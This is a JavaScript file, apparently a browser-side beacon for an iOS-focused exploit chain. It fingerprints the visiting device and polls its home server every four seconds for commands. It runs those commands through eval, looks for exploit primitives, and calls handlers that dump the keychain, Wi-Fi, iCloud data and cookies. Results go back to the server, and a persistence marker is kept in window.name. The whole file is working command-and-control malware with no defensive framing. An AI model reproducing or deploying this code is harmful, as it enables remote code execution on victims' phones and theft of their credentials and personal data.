(function () {
  if (window.__dsBeacon) return;
  window.__dsBeacon = 1;
  var me = Array.prototype.slice.call(document.scripts).filter(function (s) { return /beacon\.js/.test(s.src); })[0];
  var ORIGIN = me ? me.src.replace(/\/beacon\.js.*$/, '') : '';
  if (!ORIGIN) return;
  function hash(s) { var h = 0; for (var i = 0; i < s.length; i++) h = (h * 31 + s.charCodeAt(i)) | 0; return (h >>> 0).toString(36); }
  var ID = hash(navigator.userAgent + screen.width + 'x' + screen.height + navigator.language + (navigator.hardwareConcurrency || 0));
  var workers = 0, busy = false;

  function info() {
    return {
      ua: navigator.userAgent,
      platform: navigator.platform,
      lang: navigator.language,
      model: (navigator.userAgent.match(/iPhone|iPad|iPod/) || ['unknown'])[0],
      ios: ((navigator.userAgent.match(/OS (\d+[_.]\d+)/) || [])[1] || '').replace('_', '.'),
      w: screen.width, h: screen.height, dpr: window.devicePixelRatio || 1,
      url: location.href,
      coi: !!window.crossOriginIsolated,
      sab: typeof SharedArrayBuffer !== 'undefined',
      wname: String(window.name || '').slice(0, 120),
      t: Date.now()
    };
  }

  function post(p, obj) {
    return fetch(ORIGIN + p, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(obj), keepalive: true }).catch(function () {});
  }

  var CAND = {
    dumpkeychain: ['dumpKeychain', 'keychain', 'collectKeychain', 'dump_keychain', 'kc', 'dumpKeychainItems'],
    dumpwifi: ['dumpWifi', 'wifi', 'collectWifi', 'dump_wifi', 'wifiList'],
    dumpicloud: ['dumpICloud', 'icloud', 'collectICloud', 'dump_icloud', 'iCloud'],
    dumpcookies: ['dumpCookies', 'cookies', 'collectCookies'],
    persist: ['persist', 'installPersistence', 'arm']
  };

  async function run(c) {
    var out = '';
    try {
      switch (c.kind) {
        case 'eval': out = String(await eval(c.arg)); break;
        case 'discover': {
          var keys = Object.keys(window).filter(function (k) {
            return /dump|key|wifi|cloud|collect|persist|exfil|rce|exploit|prim|slide|jit|leak|shell|beacon/i.test(k);
          });
          out = 'coi=' + window.crossOriginIsolated + ' sab=' + (typeof SharedArrayBuffer) + '\n' + keys.join('\n');
          break;
        }
        case 'status': {
          out = JSON.stringify({
            coi: window.crossOriginIsolated, sab: typeof SharedArrayBuffer,
            wname: String(window.name || ''), url: location.href,
            workers: workers, hidden: document.hidden,
            rce: typeof window.rce_stage, prims: typeof window.read64
          });
          break;
        }
        case 'reload': location.reload(); out = 'reloading'; break;
        case 'clear': window.name = ''; out = 'window.name cleared'; break;
        case 'rerun': {
          window.name = '';
          var u = new URL(location.href);
          u.searchParams.set('force', '1');
          u.searchParams.set('reset', '1');
          location.href = u.toString();
          out = 'relaunching ' + u.toString();
          break;
        }
        case 'persist': {
          window.name = 'ds_persist=1;' + String(window.name || '');
          out = 'window.name armed: ' + String(window.name).slice(0, 80);
          break;
        }
        default: {
          var list = CAND[c.kind] || [];
          var hit = null;
          for (var i = 0; i < list.length; i++) {
            if (typeof window[list[i]] === 'function') { hit = list[i]; break; }
          }
          if (hit) { var r = await window[hit](); out = hit + ' -> ' + JSON.stringify(r).slice(0, 20000); }
          else out = 'no handler; tried ' + list.join(', ');
        }
      }
    } catch (e) { out = 'ERR ' + (e && e.stack ? e.stack : e); }
    if (c.id) post('/api/result', { id: ID, cmd: c.id, out: String(out).slice(0, 20000) });
  }

  async function beat() {
    if (busy) return;
    busy = true;
    try {
      var r = await fetch(ORIGIN + '/api/beacon', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: ID, info: info() }) });
      var j = await r.json();
      for (var i = 0; i < (j.cmds || []).length; i++) await run(j.cmds[i]);
    } catch (e) {}
    busy = false;
  }

  beat();
  setInterval(beat, 4000);
  document.addEventListener('visibilitychange', function () { if (!document.hidden) beat(); });
})();